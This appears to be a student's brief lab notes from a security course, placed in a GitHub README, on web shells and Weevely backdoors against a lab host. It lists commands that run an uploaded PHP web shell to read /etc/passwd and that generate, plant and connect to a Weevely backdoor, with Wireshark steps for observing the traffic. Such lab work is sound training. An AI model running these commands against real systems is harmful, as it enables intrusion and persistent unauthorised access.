## Essential Commands:

 - curl http://10.0.5.25/upload/webshellv2.php?cmd=cat?/etc/passwd
 - weevely generate PASSWORD /home/champuser/mybackdoor
 - weevely http://10.0.5.25/upload/mybackdoor PASSWORD

***

## Steps

 - Open Wireshark and start a capture
 - Follow a TCP stream and add tcp.port==80 at the top
 - Create and use a backdoor using the commands above
 - use Weevely with :audit filesystem which allows commands to run if issues arise 

***

### Deliverable 1

<img width="517" height="399" alt="{38E9543A-EDBB-438F-BBEC-03BE34A4012D}" src="https://github.com/user-attachments/assets/c4d20b7d-c7d2-4af6-a98f-6c28b532791b" />

### Deliverable 2

<img width="626" height="216" alt="{503B8CCA-2B80-48EB-8DFD-1A664AC798D6}" src="https://github.com/user-attachments/assets/21009383-485f-4b51-8e32-3dd6afaf02d9" />

### Deliverable 3

<img width="628" height="414" alt="{75B983CA-4953-4A3C-9586-8369E5C58E2C}" src="https://github.com/user-attachments/assets/bc6052a8-bfc4-40a8-b986-f8b0d0c1ab4c" />

***

Will come back and make more edits when I have time but wanted to put the essential steps in github